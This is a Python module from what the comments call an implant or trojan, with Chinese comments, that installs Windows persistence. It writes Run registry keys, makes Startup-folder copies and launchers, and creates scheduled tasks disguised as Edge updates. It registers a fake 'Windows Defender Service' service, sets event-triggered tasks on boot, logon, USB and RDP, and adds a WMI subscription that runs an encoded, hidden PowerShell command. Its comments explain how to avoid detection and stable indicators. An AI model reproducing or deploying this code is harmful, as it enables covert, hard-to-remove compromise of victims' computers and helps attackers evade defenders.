# -*- coding: utf-8 -*-
"""植入体 Windows 持久化 / 事件触发驻留（自 ops.py 拆出，1.0.7）。"""
import base64
import os
import shutil

from .ops_common import _RUN_NAME_POOL, _bid_tag, _launch_cmd, _mark, _run, _self_paths


def _run_name():
    """按 build 派生一个稳定的启动项名（不带序号，像正常软件名）。"""
    tag = _bid_tag()
    h = 0
    for ch in tag:
        h = (h * 131 + ord(ch)) & 0xFFFFFFFF
    return _RUN_NAME_POOL[h % len(_RUN_NAME_POOL)]


def _persist_win_run(cmdline, hklm=False):
    import winreg
    root = winreg.HKEY_LOCAL_MACHINE if hklm else winreg.HKEY_CURRENT_USER
    sub = r"Software\Microsoft\Windows\CurrentVersion\Run"
    name = _run_name()
    with winreg.OpenKey(root, sub, 0, winreg.KEY_SET_VALUE) as key:
        winreg.SetValueEx(key, name, 0, winreg.REG_SZ, cmdline)
    _mark("run", {"hive": "HKLM" if hklm else "HKCU", "name": name})
    return "已写入 %s\\Run: %s" % ("HKLM" if hklm else "HKCU", name)


def _persist_startup(cmdline):
    """启动目录持久化。

    关键约束：启动目录里的文件由 Explorer 在登录时用 ShellExecuteEx 拉起，
    按扩展名查 HKCR 关联。所以：
      * .exe  -> 直接当 PE 执行，正常
      * .pyz  -> 无关联，ShellExecuteEx 返回 TRUE 但根本不执行（静默失败）
      * .cmd/.bat -> 交给 cmd.exe 执行，可以，但会在登录瞬间闪一个黑框

    因此 .pyz / .py 形态必须走 .cmd 包装（cmd 里再调 python），
    绝不能直接把 .pyz 丢进启动目录当可执行文件，那等于没装。
    """
    appdata = os.environ.get("APPDATA") or os.path.expanduser("~")
    d = os.path.join(appdata, "Microsoft", "Windows", "Start Menu", "Programs",
                     "Startup")
    os.makedirs(d, exist_ok=True)
    _, script = _self_paths()
    base = _run_name()
    files = []
    if script.lower().endswith(".exe"):
        # exe 自包含，直接放副本即可
        dst = os.path.join(d, base + ".exe")
        shutil.copy2(script, dst)
        files.append(dst)
    else:
        # .pyz / .py：放副本 + 一个 .cmd 包装负责真正拉起
        dst = os.path.join(d, base + ".pyz")
        # 复制失败不再静默 pass。否则 files 里只有那个 .cmd，而它引用的
        # cmdline 指向可能已被 hide 删除的原始路径，登录时拉起失败；
        # auto 模式还会把它算进成功列表，冗余条数虚高。
        # 复制失败就抛，让 auto 的 errs 记下真实原因。
        try:
            shutil.copy2(script, dst)
            files.append(dst)
        except OSError as exc:
            raise RuntimeError("启动目录副本写入失败: %s" % exc)
    # .cmd 包装：exe 形态也放一份，作为「副本被杀后仍能起来」的兜底。
    # newline="" 让 Python 不做任何换行转换，自己写 \r\n
    # 若同时指定 newline="\r\n" 又手写 \r\n，会得到 \r\r\n（cmd 仍能跑，
    # 但某些解析器会把 \r 当成参数的一部分，属于隐性 bug）。
    bat = os.path.join(d, base + ".cmd")
    try:
        with open(bat, "w", encoding="gbk", newline="") as fh:
            fh.write("@echo off\r\nstart \"\" /min %s\r\n" % cmdline)
    except OSError as exc:
        raise RuntimeError("启动目录 .cmd 写入失败: %s" % exc)
    files.append(bat)
    _mark("startup", {"files": files})
    return "已复制到启动目录: %s" % d


def _persist_schtask(cmdline):
    """计划任务持久化，按权限自动降级。

    实测（Windows 10 19045 普通用户）：
        /sc onlogon、/sc onstart  -> Access is denied（必须管理员）
        /sc minute、/sc daily、/sc once -> 普通用户可创建
    因此降级链为 onlogon -> minute(每5分钟) -> daily。
    每分钟重启一次植入体虽然粗暴，但对「保证活着」最有效，
    且植入体本身有单实例判断，重复拉起会被立刻踢掉。
    """
    name = "MicrosoftEdgeUpdateTaskMachineCore"
    _run(["schtasks", "/delete", "/tn", name, "/f"])

    attempts = [
        ("onlogon", ["/sc", "onlogon", "/rl", "highest"]),
        ("onlogon", ["/sc", "onlogon"]),
        ("minute", ["/sc", "minute", "/mo", "5"]),
        ("daily", ["/sc", "daily", "/st", "09:00"]),
    ]
    last = ""
    for label, extra in attempts:
        rc, out = _run(["schtasks", "/create", "/tn", name, "/tr", cmdline]
                       + extra + ["/f"])
        if rc == 0:
            _mark("schtask", {"name": name, "trigger": label})
            return "已创建计划任务 %s（触发器 %s）" % (name, label)
        last = out.strip()[:120]
    # 四个触发器全部失败必须抛错，不能返回字符串。
    # auto 模式只按 fn() 有没有抛异常判断成败，返回字符串会被记成成功。
    # 普通用户 /RL HIGHEST 与 onlogon 必然 Access denied，这条路径失败率高。
    raise RuntimeError("计划任务创建失败: %s" % (last or "全部触发器被拒绝"))


def _persist_service(cmdline):
    name = "WinDefendSvc"
    _run(["sc", "stop", name])
    _run(["sc", "delete", name])
    rc1, out1 = _run(["sc", "create", name, "binPath=", cmdline,
                      "start=", "auto", "DisplayName=", "Windows Defender Service"])
    if rc1 != 0:
        # create 失败时不能登记台账。原实现无条件 _mark("service")，
        # 于是 unpersist 会去 sc delete 一个不存在的服务，
        # 而 auto 模式把「没抛异常」当成功，冗余条数虚高。
        # 显式抛错，让 auto 的 errs 记下真实原因。
        raise RuntimeError("服务创建失败(rc=%d): %s" % (rc1, (out1 or "").strip()[:160]))
    rc2, out2 = _run(["sc", "start", name])
    # create 成功即登记：服务已注册，start 失败（比如依赖未就绪）
    # 下次开机仍会自启，属于「已装上但当前没跑起来」，不该回滚。
    _mark("service", {"name": name})
    if rc2 != 0:
        return "已创建服务 %s（启动返回 %d: %s，重启后仍会自启）" % (
            name, rc2, (out2 or "").strip()[:100])
    return "已创建服务 %s (create=%d start=%d)" % (name, rc1, rc2)


# ====================================================== 事件触发驻留 ====
# 与 C# 轨 YjPersistEvent.cs 一一对应：同一套触发器名、同一套 XPath、
# 同一套命名派生，服务端下同一条命令两边行为一致。
#
# 为什么值得单做一套：现有的 run / startup / schtask 全是「等时间点」。
# Run 与启动目录只在登录那一刻有效，错过就得等下次重启；计划任务是固定
# 时间点，任务管理器里一眼能看到。事件触发注册的是订阅——载荷平时不存
# 在，系统出事的那一刻才被拉起，静态看没有任何周期任务。

_EVT_TRIGGERS = {
    # 开机。原写 EventID=1 是错的——System/1 是 Kernel-General 的
    # 「系统时间已变更」，跟开机无关，等于装了条时间变更触发器还占着
    # boot 的名字。真正的「操作系统已启动」是 Kernel-General 的 12 号。
    "boot": ("System",
             "*[System[EventID=12 and Provider[@Name='Microsoft-Windows-Kernel-General']]]",
             "操作系统启动（每次开机一次）", True),
    "logon": ("System", "*[System[(EventID=7001 or EventID=7002)]]",
              "用户登录 / 注销（含远程桌面）", False),
    # 睡眠恢复。原来写的 Microsoft-Windows-Kernel-Power/Operational
    # 这个通道根本不存在——Kernel-Power 只往 System / Diagnostic /
    # Thermal-* 写，日志里 RecordCount 为 0 且 wevtutil 直接报
    # 「channel could not be found」。107 实际就在 System 通道。
    "power": ("System",
              "*[System[EventID=107 and Provider[@Name='Microsoft-Windows-Kernel-Power']]]",
              "从睡眠/休眠恢复（笔记本合盖唤醒即触发）", True),
    "net": ("Microsoft-Windows-NetworkProfile/Operational", "*[System[EventID=10000]]",
            "接入新网络（换 WiFi / 插网线 / VPN 连上）", False),
    # 设备接入。DriverFrameworks-UserMode/Operational 通道在本机
    # RecordCount 为空（通道存在但没启用），2003 一条都捞不到。
    # Kernel-PnP/Configuration 的 400「设备已配置」是启用的，
    # 本机实测 127 条，USB 盘、键鼠、虚拟光驱都走这条。
    "usb": ("Microsoft-Windows-Kernel-PnP/Configuration", "*[System[EventID=400]]",
            "设备接入（USB 盘 / 外设插上）", True),
    # 远程桌面。LocalSessionManager 的 25 号在本机 0 条，实际
    # 有数据的是 21（会话登录成功）/ 24（会话断开）/ 42（会话锁定）。
    # 21 覆盖「RDP 连进来」，比 25 可靠。
    "rdp": ("Microsoft-Windows-TerminalServices-LocalSessionManager/Operational",
            "*[System[EventID=21]]", "远程桌面登录成功", False),
    # 时间变更。原写 Provider='Microsoft-Windows-Kernel-TimeService'
    # 是错的，本机 0 条。时间变更的实际 Provider 是 Kernel-General。
    "timesync": ("System",
                 "*[System[EventID=1 and Provider[@Name='Microsoft-Windows-Kernel-General']]]",
                 "系统时间被修改（快照恢复 / 校时之后）", True),
    # 服务崩溃。1000 在 Application 通道（应用崩溃），System 里没有。
    # System 的服务意外终止是 7034，本机有数据。
    "crash": ("System",
              "*[System[EventID=7034 and Provider[@Name='Service Control Manager']]]",
              "服务意外终止（借别人的崩溃顺手起一次）", True),
}

# 时间型触发器。事件触发是「系统出事那一刻才被拉起」，覆盖不到
# 「一直没人动、也没出任何事」的场景——机器锁屏挂着不动，事件型
# 触发器一条都不会响。时间型补的就是这个洞。
#
# 粒度故意不做每分钟：计划任务库里一个 1 分钟间隔的条目是最响的
# 静态特征，而且每次拉起都会在任务计划程序里留一条历史。5 分钟是
# 「保证活着」和「不显眼」的折中，配合单实例 Mutex，多拉起的立刻退出。
_TIME_SPECS = {
    "minute": (["/sc", "minute", "/mo", "5"], "每 5 分钟"),
    "hourly": (["/sc", "hourly"], "每小时"),
    "daily":  (["/sc", "daily", "/st", "09:00"], "每天 09:00"),
}


def _evt_prefix():
    """任务名前缀，按 build 派生。

    不能写死固定串——那是稳定的落地 IOC，schtasks 输出里扫一眼就定位到。
    派生出来的名字混在一堆 Edge/OneDrive 更新任务里不显眼。
    """
    h = 0
    for ch in _bid_tag():
        h = (h * 131 + ord(ch)) & 0xFFFFFFFF
    tail = "".join(chr(ord("A") + (h >> (i * 5)) % 26) for i in range(3))
    return "MicrosoftEdgeUpdateTask%s%d" % (tail, h % 100)


def _evt_add_time(spec, cmdline, ru=None):
    """装一条时间型触发器（/sc minute|hourly|daily）。返回说明串。"""
    if spec not in _TIME_SPECS:
        raise RuntimeError("没有这个时间粒度: %s（可用 %s）"
                           % (spec, ", ".join(sorted(_TIME_SPECS))))
    extra, desc = _TIME_SPECS[spec]
    name = "%s_time_%s" % (_evt_prefix(), spec)
    _run(["schtasks", "/delete", "/tn", name, "/f"])
    if len(cmdline) > 255:
        raise RuntimeError("启动命令行过长（%d 字符），schtasks /tr 上限 261"
                           % len(cmdline))
    user = ru or os.environ.get("USERNAME") or ""
    args = ["schtasks", "/create", "/tn", name, "/tr", cmdline] + extra + ["/F"]
    if user:
        args += ["/RU", user]
    rc, out = _run(args)
    if rc != 0:
        raise RuntimeError("时间触发 %s 失败: %s" % (spec, (out or "").strip()[:160]))
    _mark("time_" + spec, {"name": name, "spec": spec})
    return "时间触发 %s -> %s" % (desc, name)


def _evt_add_one(key, cmdline, ru=None):
    """装一条 schtasks ONEVENT 触发器。返回说明串，失败抛异常。"""
    chan, xpath, desc, boot = _EVT_TRIGGERS[key]
    name = "%s_%s" % (_evt_prefix(), key)
    # 同名任务先删。/f 覆盖不了「同名的另一条任务由 SYSTEM 创建」这种情况：
    # 权限不足时 /create 报拒绝而不是覆盖。
    _run(["schtasks", "/delete", "/tn", name, "/f"])

    # /tr 上限 261 字符，超了会被静默截断成半条命令行，任务能建但跑不起来。
    if len(cmdline) > 255:
        raise RuntimeError("启动命令行过长（%d 字符），schtasks /tr 上限 261"
                           % len(cmdline))

    user = ru or ("SYSTEM" if boot else os.environ.get("USERNAME") or "")
    args = ["schtasks", "/create", "/tn", name, "/tr", cmdline,
            "/sc", "ONEVENT", "/EC", chan, "/MO", xpath, "/F"]
    if user:
        args += ["/RU", user]
    rc, out = _run(args)

    # 非管理员指定 /RU SYSTEM 会被直接拒（Access is denied），但这条触发器
    # 本身对普通用户身份照样能装。降级重试一次，别让整个 all 因为这一条崩掉。
    if rc != 0 and user and user.upper() == "SYSTEM":
        args2 = [a for a in args]
        i = args2.index("/RU")
        del args2[i:i + 2]
        args2 += ["/RU", os.environ.get("USERNAME") or ""]
        rc, out = _run(args2)
        if rc == 0:
            user = os.environ.get("USERNAME") or ""
            out = (out or "") + "（非管理员，降级为当前用户）"

    if rc != 0:
        raise RuntimeError("%s 失败: %s" % (key, (out or "").strip()[:160]))
    _mark("evt_" + key, {"name": name, "channel": chan, "xpath": xpath})
    return "%s -> %s（通道 %s，身份 %s）" % (desc, name, chan, user or "-")


def _evt_add_process(cmdline):
    """进程创建触发：WMI 外延事件订阅。

    Win32_ProcessStartTrace 是外延事件类，内核在进程创建时主动上报，
    订阅端不需要 WITHIN 轮询。这是它和 __InstanceModificationEvent 的
    本质区别——后者的 WITHIN 子句让 WMI 每 N 秒查一遍快照，任务管理器
    里能看到一个常驻 WMIPrvSE 在按固定间隔干活。

    副作用必须处理：任何程序启动都会触发一次。动作串里先探测单实例
    Mutex，已被占用说明本马还活着，直接退出。不做这层判重的话，开机的
    头两分钟本马会被拉起上百次，每次抢锁失败退出，事件日志里刷出一片
    进程创建记录，比不装更显眼。
    """
    name = "%s_proc" % _evt_prefix()
    mutex = _mutex_name()

    # 拆出 exe 与参数。原来直接 strip('"') 整串丢给 -FilePath，路径带空格
    # 或后面跟了参数时 Start-Process 会报错——它把整串当文件名。
    raw = cmdline.strip()
    if raw.startswith('"'):
        end = raw.find('"', 1)
        exe = raw[1:end] if end > 0 else raw.strip('"')
        rest = raw[end + 1:].strip() if end > 0 else ""
    else:
        parts = raw.split(" ", 1)
        exe = parts[0]
        rest = parts[1].strip() if len(parts) > 1 else ""

    # PowerShell 探测命名对象：WMI 的 CommandLineEventConsumer 只能执行
    # 命令行，没有条件判断能力；cmd 的 if exist 只能判文件，判不了 Mutex。
    if rest:
        launch = ("Start-Process -FilePath '%s' -ArgumentList '%s' -WindowStyle Hidden"
                  % (_ps_quote_body(exe), _ps_quote_body(rest)))
    else:
        launch = "Start-Process -FilePath '%s' -WindowStyle Hidden" % _ps_quote_body(exe)

    ps = ("$m=$null;try{$m=[System.Threading.Mutex]::OpenExisting('%s');"
          "$m.Dispose();exit}catch{};%s" % (_ps_quote_body(mutex), launch))
    enc = base64.b64encode(ps.encode("utf-16-le")).decode()
    action = ('powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden '
              '-EncodedCommand %s' % enc)

    script = """
$ErrorActionPreference='Stop'
$n='%(name)s'
$q='SELECT * FROM Win32_ProcessStartTrace'
$p=%(payload)s
Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding |
  Where-Object { $_.Filter.Name -eq $n } | Remove-WmiObject
Get-WmiObject -Namespace root\\subscription -Class __EventFilter |
  Where-Object { $_.Name -eq $n } | Remove-WmiObject
Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer |
  Where-Object { $_.Name -eq $n } | Remove-WmiObject
$f = Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{
  Name=$n; EventNamespace='root\\cimv2'; QueryLanguage='WQL'; Query=$q }
$c = Set-WmiInstance -Namespace root\\subscription -Class CommandLineEventConsumer -Arguments @{
  Name=$n; CommandLineTemplate=$p; RunInteractively=$false }
Set-WmiInstance -Namespace root\\subscription -Class __FilterToConsumerBinding -Arguments @{
  Filter=$f; Consumer=$c }
Write-Output 'installed'
""" % {"name": name, "payload": _ps_quote(action)}

    rc, out = _run(["powershell", "-NoProfile", "-NonInteractive",
                    "-ExecutionPolicy", "Bypass", "-Command", script])
    if "installed" not in (out or "").lower():
        raise RuntimeError("WMI 订阅失败: %s" % (out or "").strip()[:200])
    _mark("evt_process", {"name": name, "class": "Win32_ProcessStartTrace"})
    return "进程创建触发 -> WMI 外延订阅 %s（含判重）" % name


def _ps_quote(s):
    """把字符串包成 PowerShell 单引号字面量。"""
    return "'" + s.replace("'", "''") + "'"


def _ps_quote_body(s):
    """同上，但不加外层引号——调用处已经手写了引号。

    单独留这个函数是为了让调用点读起来一致：拼 PowerShell 片段时统一走
    这里转义，避免有的地方转了有的地方没转。
    """
    return s.replace("'", "''")


def _mutex_name():
    """与 C# 侧 Util.MutexName() 同构：build 派生的 GUID 形态。"""
    import hashlib
    h = hashlib.sha256(("m" + _bid_tag()).encode()).hexdigest()
    return "%s-%s-%s-%s-%s" % (h[:8], h[8:12], h[12:16], h[16:20], h[20:32])


def evt_persist(action="list", trigger="", cmdline=None, ru=None):
    """事件触发驻留的统一入口。返回 (说明串, 是否全部成功)。"""
    if action == "list":
        return _evt_list(), True
    if action == "del":
        return _evt_del(trigger), True
    if action != "add":
        return "未知 action: %s（可用 add / del / list）" % action, False

    cmdline = cmdline or _launch_cmd()
    key = (trigger or "process").lower()

    # 时间型：trigger=minute / hourly / daily
    if key in _TIME_SPECS:
        try:
            return _evt_add_time(key, cmdline, ru), True
        except Exception as exc:
            return "时间触发 %s 失败: %s" % (key, exc), False

    if key == "all":
        # all 同时铺事件型与时间型：事件型覆盖「系统出事」，时间型兜底
        # 「什么都没发生但需要保活」。两类互不依赖，任一存活即可。
        order = ["boot", "logon", "power", "net", "usb", "process"]
        lines, ok = [], 0
        for k in order:
            try:
                if k == "process":
                    lines.append("  " + _evt_add_process(cmdline))
                else:
                    lines.append("  " + _evt_add_one(k, cmdline, ru))
                ok += 1
            except Exception as exc:
                lines.append("  %s 失败: %s" % (k, exc))
        try:
            lines.append("  " + _evt_add_time("minute", cmdline, ru))
            ok += 1
        except Exception as exc:
            lines.append("  minute 失败: %s" % exc)
        return "事件触发驻留 %d/%d 条:\n%s" % (ok, len(order) + 1, "\n".join(lines)), ok > 0

    try:
        if key == "process":
            return _evt_add_process(cmdline), True
        if key not in _EVT_TRIGGERS:
            return ("没有这个触发器: %s（可选 %s / process / minute / hourly / daily / all）"
                    % (key, ", ".join(sorted(_EVT_TRIGGERS)))), False
        return _evt_add_one(key, cmdline, ru), True
    except Exception as exc:
        msg = str(exc)
        # _evt_add_one 抛的串已经带了 "<key> 失败: " 前缀，别再叠一层
        if msg.startswith("%s 失败" % key):
            return msg, False
        return "%s 失败: %s" % (key, msg), False


def _evt_list():
    pre = _evt_prefix()
    lines = ["===== 事件触发驻留 =====", "任务名前缀  %s_*" % pre, ""]
    rc, out = _run(["schtasks", "/query", "/fo", "csv", "/nh"])
    found = 0
    for ln in (out or "").splitlines():
        if pre + "_" not in ln:
            continue
        found += 1
        lines.append("  [已装] " + ln.split(",")[0].strip().strip('"'))
    if not found:
        lines.append("  （没有已装的事件触发器）")

    rc, out = _run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
                    "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
                    "| Where-Object { $_.Name -like '%s*' } "
                    "| ForEach-Object { $_.Name + '  <-  ' + $_.Query }" % pre])
    wmi = (out or "").strip()
    if wmi:
        lines += ["", "WMI 外延事件订阅:", "  " + wmi.replace("\r\n", "\n  ")]

    lines += ["", "可用触发器（trigger=<名字>）:"]
    for k in sorted(_EVT_TRIGGERS):
        lines.append("  %-10s %s" % (k, _EVT_TRIGGERS[k][2]))
    lines.append("  %-10s %s" % ("process", "进程创建（WMI 外延事件，任何程序启动都触发）"))
    lines += ["", "时间触发（事件型覆盖不到「什么都没发生」的时候）:"]
    for k in sorted(_TIME_SPECS):
        lines.append("  %-10s %s" % (k, _TIME_SPECS[k][1]))
    lines.append("  %-10s %s" % ("all", "事件型全装 + minute 兜底"))
    return "\n".join(lines)


def _evt_del(trigger=""):
    pre = _evt_prefix()
    done = []
    if not trigger or trigger == "all":
        rc, out = _run(["schtasks", "/query", "/fo", "csv", "/nh"])
        for ln in (out or "").splitlines():
            if pre + "_" not in ln:
                continue
            name = ln.split(",")[0].strip().strip('"')
            if name:
                _run(["schtasks", "/delete", "/tn", name, "/f"])
                done.append(name)
        _run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
              "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding "
              "| Where-Object { $_.Filter.Name -like '%s*' } | Remove-WmiObject;"
              "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
              "| Where-Object { $_.Name -like '%s*' } | Remove-WmiObject;"
              "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer "
              "| Where-Object { $_.Name -like '%s*' } | Remove-WmiObject"
              % (pre, pre, pre)])
        done.append("WMI 订阅")
    else:
        # 时间型的任务名是 <pre>_time_<spec>，不是 <pre>_<trigger>
        name = ("%s_time_%s" % (pre, trigger)) if trigger in _TIME_SPECS \
            else ("%s_%s" % (pre, trigger))
        _run(["schtasks", "/delete", "/tn", name, "/f"])
        done.append(name)
        if trigger == "process":
            n = "%s_proc" % pre
            _run(["powershell", "-NoProfile", "-NonInteractive", "-Command",
                  "Get-WmiObject -Namespace root\\subscription -Class __FilterToConsumerBinding "
                  "| Where-Object { $_.Filter.Name -eq '%s' } | Remove-WmiObject;"
                  "Get-WmiObject -Namespace root\\subscription -Class __EventFilter "
                  "| Where-Object { $_.Name -eq '%s' } | Remove-WmiObject;"
                  "Get-WmiObject -Namespace root\\subscription -Class CommandLineEventConsumer "
                  "| Where-Object { $_.Name -eq '%s' } | Remove-WmiObject" % (n, n, n)])
            done.append("WMI 订阅")
    return "已拆除: " + ", ".join(done) if done else "没有找到需要拆除的事件触发器"
